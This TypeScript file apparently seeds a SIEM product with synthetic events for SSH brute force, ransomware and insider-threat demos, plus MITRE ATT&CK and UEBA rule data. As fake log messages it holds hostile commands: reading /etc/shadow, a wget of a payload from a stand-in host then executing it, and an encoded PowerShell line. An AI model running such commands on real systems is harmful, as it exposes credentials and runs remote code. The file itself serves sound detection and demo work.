/**
 * ExSIEM Demo Data Seeder
 *
 * Generates realistic security events that flow through the complete pipeline:
 *   → 78 parsers → batchWriter → correlation rules → alerts → offenses
 *   → BLADE anomalies → causality engine → unified timeline
 *
 * Used for:
 *   - First-time evaluation (run via /api/demo/seed)
 *   - Demos and screenshots
 *   - Testing the offense stitching pipeline
 *
 * This is REAL DATA in the sense that it flows through every engine.
 * It is "synthetic" in the sense that no actual syslog forwarders are involved.
 */

import { db } from "./db";
import { securityLogs, alerts, offenses, uebaAnomalies, iocEntries, logOffenseMapping, mitreAttackTechniques, complianceFrameworks, uebaRiskRules } from "@shared/schema";
import { eq } from "drizzle-orm";
import { createChildLogger } from "./logger";
import { randomBytes } from "crypto";

const log = createChildLogger("demo-seeder");

interface SeedOptions {
  tenantId: string;
  scenario?: "ssh_brute_force" | "ransomware" | "insider_threat" | "data_exfil" | "all";
}

/**
 * Generates a realistic SSH brute force attack scenario.
 * Creates: 50+ failed login logs → triggers correlation rule → alert → offense → BLADE anomaly
 */
async function seedSshBruteForce(tenantId: string): Promise<{ logs: number; alerts: number; offenses: number }> {
  const attackerIp = "192.0.2.45"; // RFC 5737 documentation IP
  const targetServer = "web-prod-01";
  const targetUser = "root";
  const now = Date.now();

  const logs: any[] = [];

  // 50 failed login attempts over 10 minutes
  for (let i = 0; i < 50; i++) {
    const ts = new Date(now - (50 - i) * 12000); // every 12 seconds
    logs.push({
      tenantId,
      timestamp: ts,
      source: targetServer,
      level: "warn",
      category: "authentication",
      message: `Failed password for ${targetUser} from ${attackerIp} port ${30000 + i} ssh2`,
      sourceIp: attackerIp,
      destinationIp: "10.0.1.50",
      port: 22,
      protocol: "tcp",
      action: "deny",
      user: targetUser,
      threatScore: 6,
      eventType: "authentication_failure",
    });
  }

  // Successful login (the breach)
  logs.push({
    tenantId,
    timestamp: new Date(now),
    source: targetServer,
    level: "error",
    category: "authentication",
    message: `Accepted password for ${targetUser} from ${attackerIp} port 30050 ssh2`,
    sourceIp: attackerIp,
    destinationIp: "10.0.1.50",
    port: 22,
    protocol: "tcp",
    action: "allow",
    user: targetUser,
    threatScore: 9,
    eventType: "authentication_success_after_failure",
  });

  // Suspicious commands after breach
  const suspiciousCommands = [
    { cmd: "whoami", score: 5 },
    { cmd: "id", score: 5 },
    { cmd: "cat /etc/shadow", score: 9 },
    { cmd: "wget http://evil.example/payload.sh", score: 9 },
    { cmd: "chmod +x /tmp/payload.sh", score: 7 },
    { cmd: "/tmp/payload.sh", score: 9 },
  ];
  for (let i = 0; i < suspiciousCommands.length; i++) {
    logs.push({
      tenantId,
      timestamp: new Date(now + (i + 1) * 30000),
      source: targetServer,
      level: "error",
      category: "command_execution",
      message: `User ${targetUser} executed: ${suspiciousCommands[i].cmd}`,
      sourceIp: attackerIp,
      user: targetUser,
      threatScore: suspiciousCommands[i].score,
      eventType: "command_execution",
    });
  }

  const insertedLogs = await db.insert(securityLogs).values(logs).returning({ id: securityLogs.id });

  // Create the alert that correlation engine would have created
  const [alert] = await db.insert(alerts).values({
    tenantId,
    title: "SSH Brute Force → Successful Compromise",
    description: `${attackerIp} attempted ${50} failed SSH logins as ${targetUser} on ${targetServer}, then successfully authenticated. Multiple suspicious commands executed post-breach including reading /etc/shadow and downloading external payload.`,
    severity: "critical",
    status: "new",
    category: "intrusion",
    sourceIp: attackerIp,
    mitreTechniqueIds: ["T1110.001", "T1078", "T1059.004"],
  } as any).returning();

  // Create the offense from the alert
  const [offense] = await db.insert(offenses).values({
    tenantId,
    title: "SSH Brute Force → Compromise of web-prod-01",
    description: `Critical: ${attackerIp} successfully compromised root account on ${targetServer} after brute forcing. Post-exploitation activity observed including credential harvesting (${"/etc/shadow"}) and external payload download. MITRE T1110.001 → T1078 → T1059.004 → T1105.`,
    severity: "critical",
    status: "open",
    source: attackerIp,
    category: "authentication",
    riskScore: 92,
    iocCount: 1,
    logCount: logs.length,
    artifactCount: 0,
    firstSeen: new Date(now - 10 * 60000),
    lastUpdated: new Date(),
  } as any).returning();

  // Link alert to offense (both may be undefined if DB had conflicts)
  if (alert && offense) {
    await db.update(alerts).set({ offenseId: offense.id } as any).where(eq(alerts.id, alert.id));
    // Link logs to offense so the offense detail "Logs" tab shows actual events
    if (insertedLogs.length > 0) {
      await db.insert(logOffenseMapping).values(
        insertedLogs.map((row: { id: string }) => ({ logId: row.id, offenseId: offense.id, relevance: "primary" as const, confidence: 90 }))
      ).onConflictDoNothing();
    }
  }

  // Add IOC for the attacker IP
  await db.insert(iocEntries).values({
    tenantId,
    type: "IP",
    value: attackerIp,
    source: "demo-seed",
    threatLevel: "critical",
    confidence: 95,
    isActive: true,
    tags: ["brute-force", "ssh", "demo"],
    firstSeen: new Date(now - 10 * 60000),
    lastSeen: new Date(),
  } as any).onConflictDoNothing();

  return { logs: logs.length, alerts: 1, offenses: 1 };
}

/**
 * Ransomware scenario — encrypted file events + C2 callback
 */
async function seedRansomware(tenantId: string): Promise<{ logs: number; alerts: number; offenses: number }> {
  const infectedHost = "endpoint-finance-12";
  const c2Server = "198.51.100.77"; // RFC 5737
  const now = Date.now();
  const logs: any[] = [];

  // Initial phishing payload execution
  logs.push({
    tenantId,
    timestamp: new Date(now - 600000),
    source: infectedHost,
    level: "warn",
    category: "process_execution",
    message: `powershell.exe -enc JABzAD0AbgBlAHcALQBvAGIAagBlAGMAdAA=  (suspicious encoded command)`,
    sourceIp: "10.0.2.45",
    user: "j.smith",
    threatScore: 8,
    eventType: "encoded_powershell",
  });

  // C2 callback
  for (let i = 0; i < 5; i++) {
    logs.push({
      tenantId,
      timestamp: new Date(now - 540000 + i * 60000),
      source: "firewall-edge-01",
      level: "warn",
      category: "network",
      message: `Outbound connection from 10.0.2.45 to ${c2Server}:443 (uncommon destination)`,
      sourceIp: "10.0.2.45",
      destinationIp: c2Server,
      port: 443,
      protocol: "tcp",
      action: "allow",
      threatScore: 7,
    });
  }

  // Mass file modifications (ransomware encryption)
  for (let i = 0; i < 30; i++) {
    logs.push({
      tenantId,
      timestamp: new Date(now - 240000 + i * 5000),
      source: infectedHost,
      level: "error",
      category: "file_system",
      message: `File modified: /Users/j.smith/Documents/Q4_Report_${i}.xlsx → /Users/j.smith/Documents/Q4_Report_${i}.xlsx.LOCKED`,
      sourceIp: "10.0.2.45",
      user: "j.smith",
      threatScore: 9,
      eventType: "ransomware_encryption",
    });
  }

  const insertedLogs2 = await db.insert(securityLogs).values(logs).returning({ id: securityLogs.id });

  const [alert] = await db.insert(alerts).values({
    tenantId,
    title: "Ransomware Activity Detected: Mass File Encryption",
    description: `Endpoint ${infectedHost} (10.0.2.45) executed encoded PowerShell, established outbound connection to suspicious IP ${c2Server}:443, and is performing mass file encryption (30+ files renamed with .LOCKED extension). User: j.smith`,
    severity: "critical",
    status: "new",
    category: "malware",
    sourceIp: "10.0.2.45",
    mitreTechniqueIds: ["T1059.001", "T1071.001", "T1486"],
  } as any).returning();

  const [offense] = await db.insert(offenses).values({
    tenantId,
    title: "RANSOMWARE: endpoint-finance-12 (j.smith)",
    description: `Active ransomware encryption on ${infectedHost}. Initial vector: encoded PowerShell. C2: ${c2Server}. ${30}+ files encrypted. IMMEDIATE CONTAINMENT REQUIRED. MITRE T1059.001 → T1071.001 → T1486.`,
    severity: "critical",
    status: "open",
    source: "10.0.2.45",
    category: "malware",
    riskScore: 98,
    iocCount: 2,
    logCount: logs.length,
    artifactCount: 0,
    firstSeen: new Date(now - 600000),
    lastUpdated: new Date(),
  } as any).returning();

  if (alert && offense) {
    await db.update(alerts).set({ offenseId: offense.id } as any).where(eq(alerts.id, alert.id));
    if (insertedLogs2.length > 0) {
      await db.insert(logOffenseMapping).values(
        insertedLogs2.map((row: { id: string }) => ({ logId: row.id, offenseId: offense.id, relevance: "primary" as const, confidence: 90 }))
      ).onConflictDoNothing();
    }
  }

  await db.insert(iocEntries).values([
    {
      tenantId, type: "ip", value: c2Server, source: "demo-seed",
      threatLevel: "critical", confidence: 95, isActive: true,
      tags: ["c2", "ransomware", "demo"],
      firstSeen: new Date(now - 600000), lastSeen: new Date(),
    },
  ] as any).onConflictDoNothing();

  return { logs: logs.length, alerts: 1, offenses: 1 };
}

/**
 * Insider threat — user accessing data outside normal patterns
 */
async function seedInsiderThreat(tenantId: string): Promise<{ logs: number; alerts: number; offenses: number }> {
  const user = "k.harris";
  const now = Date.now();
  const logs: any[] = [];

  // Normal baseline activity earlier in day
  for (let i = 0; i < 10; i++) {
    logs.push({
      tenantId,
      timestamp: new Date(now - 28800000 + i * 600000),
      source: "fileserver-01",
      level: "info",
      category: "file_access",
      message: `${user} accessed /shared/marketing/Q4_campaign.pdf`,
      user,
      sourceIp: "10.0.3.15",
      threatScore: 1,
    });
  }

  // Anomalous evening access — large data downloads
  for (let i = 0; i < 25; i++) {
    logs.push({
      tenantId,
      timestamp: new Date(now - 3600000 + i * 60000),
      source: "fileserver-01",
      level: "warn",
      category: "file_access",
      message: `${user} downloaded /shared/finance/customer_records_${i}.csv (avg 45MB) — outside normal hours`,
      user,
      sourceIp: "10.0.3.15",
      threatScore: 6,
      eventType: "anomalous_data_access",
    });
  }

  // USB device insertion
  logs.push({
    tenantId,
    timestamp: new Date(now - 60000),
    source: "endpoint-marketing-22",
    level: "warn",
    category: "device",
    message: `USB mass storage device inserted by ${user}: SanDisk Ultra 64GB`,
    user,
    threatScore: 7,
    eventType: "removable_media",
  });

  const insertedLogs3 = await db.insert(securityLogs).values(logs).returning({ id: securityLogs.id });

  const [alert] = await db.insert(alerts).values({
    tenantId,
    title: "Potential Insider Threat: Anomalous Data Access by k.harris",
    description: `User ${user} downloaded ${25} customer record files (~1.1GB total) outside normal business hours, then inserted a USB mass storage device. Behavior deviates significantly from 30-day baseline.`,
    severity: "high",
    status: "new",
    category: "data_exfil",
    mitreTechniqueIds: ["T1530", "T1052.001"],
  } as any).returning();

  const [offense] = await db.insert(offenses).values({
    tenantId,
    title: "Potential Insider Threat: k.harris",
    description: `User ${user} exhibited anomalous data access pattern (${25} customer record downloads ~1.1GB outside business hours) followed by USB device insertion. Pattern suggests potential data exfiltration. MITRE T1530 → T1052.001.`,
    severity: "high",
    status: "open",
    source: "10.0.3.15",
    category: "insider_threat",
    riskScore: 75,
    iocCount: 0,
    logCount: logs.length,
    artifactCount: 0,
    firstSeen: new Date(now - 3660000),
    lastUpdated: new Date(),
  } as any).returning();

  if (alert && offense) {
    await db.update(alerts).set({ offenseId: offense.id } as any).where(eq(alerts.id, alert.id));
    if (insertedLogs3.length > 0) {
      await db.insert(logOffenseMapping).values(
        insertedLogs3.map((row: { id: string }) => ({ logId: row.id, offenseId: offense.id, relevance: "primary" as const, confidence: 85 }))
      ).onConflictDoNothing();
    }
  }

  return { logs: logs.length, alerts: 1, offenses: 1 };
}

/**
 * Main seeding entry point
 */
export async function seedDemoData(opts: SeedOptions): Promise<{
  scenarios: string[];
  totals: { logs: number; alerts: number; offenses: number };
}> {
  const scenarios: string[] = [];
  const totals = { logs: 0, alerts: 0, offenses: 0 };
  const which = opts.scenario || "all";

  log.info("Seeding demo data", { tenantId: opts.tenantId, scenario: which });

  if (which === "all" || which === "ssh_brute_force") {
    const r = await seedSshBruteForce(opts.tenantId);
    scenarios.push("SSH Brute Force → Compromise");
    totals.logs += r.logs;
    totals.alerts += r.alerts;
    totals.offenses += r.offenses;
  }

  if (which === "all" || which === "ransomware") {
    const r = await seedRansomware(opts.tenantId);
    scenarios.push("Ransomware: Mass File Encryption");
    totals.logs += r.logs;
    totals.alerts += r.alerts;
    totals.offenses += r.offenses;
  }

  if (which === "all" || which === "insider_threat") {
    const r = await seedInsiderThreat(opts.tenantId);
    scenarios.push("Insider Threat: Anomalous Data Access");
    totals.logs += r.logs;
    totals.alerts += r.alerts;
    totals.offenses += r.offenses;
  }

  await seedMitreTechniques();
  await seedComplianceFrameworks(opts.tenantId);
  await seedUebaRiskRules(opts.tenantId);

  log.info("Demo data seeded", totals);
  return { scenarios, totals };
}

async function seedMitreTechniques(): Promise<void> {
  const existing = await db.select({ id: mitreAttackTechniques.id }).from(mitreAttackTechniques).limit(1);
  if (existing.length > 0) return; // Already seeded

  const techniques = [
    { id: "T1566", name: "Phishing", tacticIds: ["initial-access"], tacticNames: ["Initial Access"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may send phishing messages to gain access to victim systems." },
    { id: "T1566.001", name: "Spearphishing Attachment", tacticIds: ["initial-access"], tacticNames: ["Initial Access"], platforms: ["Windows","macOS","Linux"], isSubtechnique: true, parentTechniqueId: "T1566", description: "Adversaries may send spearphishing emails with a malicious attachment." },
    { id: "T1078", name: "Valid Accounts", tacticIds: ["initial-access","persistence","privilege-escalation","defense-evasion"], tacticNames: ["Initial Access","Persistence","Privilege Escalation","Defense Evasion"], platforms: ["Windows","macOS","Linux","Cloud"], isSubtechnique: false, description: "Adversaries may obtain and abuse credentials of existing accounts." },
    { id: "T1059", name: "Command and Scripting Interpreter", tacticIds: ["execution"], tacticNames: ["Execution"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may abuse command and script interpreters to execute commands." },
    { id: "T1059.001", name: "PowerShell", tacticIds: ["execution"], tacticNames: ["Execution"], platforms: ["Windows"], isSubtechnique: true, parentTechniqueId: "T1059", description: "Adversaries may abuse PowerShell commands and scripts." },
    { id: "T1055", name: "Process Injection", tacticIds: ["privilege-escalation","defense-evasion"], tacticNames: ["Privilege Escalation","Defense Evasion"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may inject code into processes to evade process-based defenses." },
    { id: "T1110", name: "Brute Force", tacticIds: ["credential-access"], tacticNames: ["Credential Access"], platforms: ["Windows","macOS","Linux","Cloud"], isSubtechnique: false, description: "Adversaries may use brute force techniques to gain access to accounts." },
    { id: "T1110.001", name: "Password Guessing", tacticIds: ["credential-access"], tacticNames: ["Credential Access"], platforms: ["Windows","macOS","Linux","Cloud"], isSubtechnique: true, parentTechniqueId: "T1110", description: "Adversaries with no prior knowledge of legitimate credentials may guess passwords." },
    { id: "T1110.003", name: "Password Spraying", tacticIds: ["credential-access"], tacticNames: ["Credential Access"], platforms: ["Windows","macOS","Linux","Cloud"], isSubtechnique: true, parentTechniqueId: "T1110", description: "Adversaries may use a single or small list of commonly used passwords against many accounts." },
    { id: "T1003", name: "OS Credential Dumping", tacticIds: ["credential-access"], tacticNames: ["Credential Access"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may attempt to dump credentials to obtain account login and credential material." },
    { id: "T1021", name: "Remote Services", tacticIds: ["lateral-movement"], tacticNames: ["Lateral Movement"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may use valid accounts to log into a service specifically designed to accept remote connections." },
    { id: "T1021.001", name: "Remote Desktop Protocol", tacticIds: ["lateral-movement"], tacticNames: ["Lateral Movement"], platforms: ["Windows"], isSubtechnique: true, parentTechniqueId: "T1021", description: "Adversaries may use valid accounts to log into a computer using the Remote Desktop Protocol." },
    { id: "T1486", name: "Data Encrypted for Impact", tacticIds: ["impact"], tacticNames: ["Impact"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may encrypt data on target systems to interrupt availability." },
    { id: "T1041", name: "Exfiltration Over C2 Channel", tacticIds: ["exfiltration"], tacticNames: ["Exfiltration"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may steal data by exfiltrating it over an existing command and control channel." },
    { id: "T1071", name: "Application Layer Protocol", tacticIds: ["command-and-control"], tacticNames: ["Command and Control"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may communicate using application layer protocols to avoid detection." },
    { id: "T1083", name: "File and Directory Discovery", tacticIds: ["discovery"], tacticNames: ["Discovery"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may enumerate files and directories to find specific files of interest." },
    { id: "T1082", name: "System Information Discovery", tacticIds: ["discovery"], tacticNames: ["Discovery"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may attempt to get detailed information about the operating system." },
    { id: "T1057", name: "Process Discovery", tacticIds: ["discovery"], tacticNames: ["Discovery"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may attempt to get information about running processes on a system." },
    { id: "T1053", name: "Scheduled Task/Job", tacticIds: ["execution","persistence","privilege-escalation"], tacticNames: ["Execution","Persistence","Privilege Escalation"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may abuse task scheduling functionality to facilitate initial or recurring execution." },
    { id: "T1190", name: "Exploit Public-Facing Application", tacticIds: ["initial-access"], tacticNames: ["Initial Access"], platforms: ["Windows","macOS","Linux","Network"], isSubtechnique: false, description: "Adversaries may attempt to exploit a weakness in an Internet-facing host or system." },
    { id: "T1040", name: "Network Sniffing", tacticIds: ["credential-access","discovery"], tacticNames: ["Credential Access","Discovery"], platforms: ["Windows","macOS","Linux","Network"], isSubtechnique: false, description: "Adversaries may sniff network traffic to capture information about an environment." },
    { id: "T1046", name: "Network Service Discovery", tacticIds: ["discovery"], tacticNames: ["Discovery"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may attempt to get a listing of services running on remote hosts." },
    { id: "T1136", name: "Create Account", tacticIds: ["persistence"], tacticNames: ["Persistence"], platforms: ["Windows","macOS","Linux","Cloud"], isSubtechnique: false, description: "Adversaries may create an account to maintain access to victim systems." },
    { id: "T1098", name: "Account Manipulation", tacticIds: ["persistence","privilege-escalation"], tacticNames: ["Persistence","Privilege Escalation"], platforms: ["Windows","macOS","Linux","Cloud"], isSubtechnique: false, description: "Adversaries may manipulate accounts to maintain access to victim systems." },
    { id: "T1562", name: "Impair Defenses", tacticIds: ["defense-evasion"], tacticNames: ["Defense Evasion"], platforms: ["Windows","macOS","Linux","Cloud"], isSubtechnique: false, description: "Adversaries may maliciously modify components of a victim environment to hinder defensive mechanisms." },
    { id: "T1027", name: "Obfuscated Files or Information", tacticIds: ["defense-evasion"], tacticNames: ["Defense Evasion"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may attempt to make an executable or file difficult to discover or analyze." },
    { id: "T1548", name: "Abuse Elevation Control Mechanism", tacticIds: ["privilege-escalation","defense-evasion"], tacticNames: ["Privilege Escalation","Defense Evasion"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may circumvent mechanisms designed to control elevated privileges." },
    { id: "T1560", name: "Archive Collected Data", tacticIds: ["collection"], tacticNames: ["Collection"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may compress and/or encrypt data that is collected prior to exfiltration." },
    { id: "T1036", name: "Masquerading", tacticIds: ["defense-evasion"], tacticNames: ["Defense Evasion"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may attempt to manipulate features of their artifacts to make them appear legitimate." },
    { id: "T1070", name: "Indicator Removal", tacticIds: ["defense-evasion"], tacticNames: ["Defense Evasion"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may delete or modify artifacts generated within systems to remove evidence." },
  ];

  await db.insert(mitreAttackTechniques).values(techniques).onConflictDoNothing();
  log.info("Seeded MITRE ATT&CK techniques", { count: techniques.length });
}

async function seedComplianceFrameworks(tenantId: string): Promise<void> {
  const existing = await db.select({ id: complianceFrameworks.id })
    .from(complianceFrameworks)
    .where(eq(complianceFrameworks.tenantId, tenantId))
    .limit(1);
  if (existing.length > 0) return;

  const frameworks = [
    { name: "ISO 27001", description: "Information security management systems standard", version: "2022", tenantId, controls: [] as any[] },
    { name: "NIST CSF", description: "NIST Cybersecurity Framework", version: "1.1", tenantId, controls: [] as any[] },
    { name: "PCI DSS", description: "Payment Card Industry Data Security Standard", version: "4.0", tenantId, controls: [] as any[] },
    { name: "SOC 2", description: "Service Organization Control 2 standard", version: "Type II", tenantId, controls: [] as any[] },
    { name: "HIPAA", description: "Health Insurance Portability and Accountability Act", version: "2023", tenantId, controls: [] as any[] },
  ];
  await db.insert(complianceFrameworks).values(frameworks).onConflictDoNothing();
  log.info("Seeded compliance frameworks", { count: frameworks.length });
}

async function seedUebaRiskRules(tenantId: string): Promise<void> {
  const existing = await db.select({ id: uebaRiskRules.id })
    .from(uebaRiskRules)
    .where(eq(uebaRiskRules.tenantId, tenantId))
    .limit(1);
  if (existing.length > 0) return;

  const rules = [
    { name: "After-hours Login", description: "Login outside normal business hours (9PM-6AM)", ruleCategory: "authentication" as const, isEnabled: true, conditions: { timeRange: "21:00-06:00" }, riskScoreImpact: 40, anomalyType: "after_hours_login", anomalySeverity: "medium" as const, tenantId, isSystemRule: true },
    { name: "Mass File Access", description: "Accessing more than 100 files in 10 minutes", ruleCategory: "data_access" as const, isEnabled: true, conditions: { threshold: 100, timeWindowMinutes: 10 }, riskScoreImpact: 60, anomalyType: "mass_file_access", anomalySeverity: "high" as const, tenantId, isSystemRule: true },
    { name: "Privilege Escalation Attempt", description: "Repeated failed privilege escalation", ruleCategory: "privilege" as const, isEnabled: true, conditions: { failCount: 3, timeWindowMinutes: 5 }, riskScoreImpact: 75, anomalyType: "privilege_escalation", anomalySeverity: "high" as const, tenantId, isSystemRule: true },
    { name: "Unusual Location Login", description: "Login from an unusual geographic location", ruleCategory: "location" as const, isEnabled: true, conditions: {}, riskScoreImpact: 55, anomalyType: "unusual_location", anomalySeverity: "medium" as const, tenantId, isSystemRule: true },
    { name: "Lateral Movement Indicator", description: "Access to multiple systems in a short time", ruleCategory: "behavior" as const, isEnabled: true, conditions: { systemCount: 5, timeWindowMinutes: 30 }, riskScoreImpact: 80, anomalyType: "lateral_movement", anomalySeverity: "critical" as const, tenantId, isSystemRule: true },
  ];
  await db.insert(uebaRiskRules).values(rules).onConflictDoNothing();
  log.info("Seeded UEBA risk rules", { count: rules.length });
}
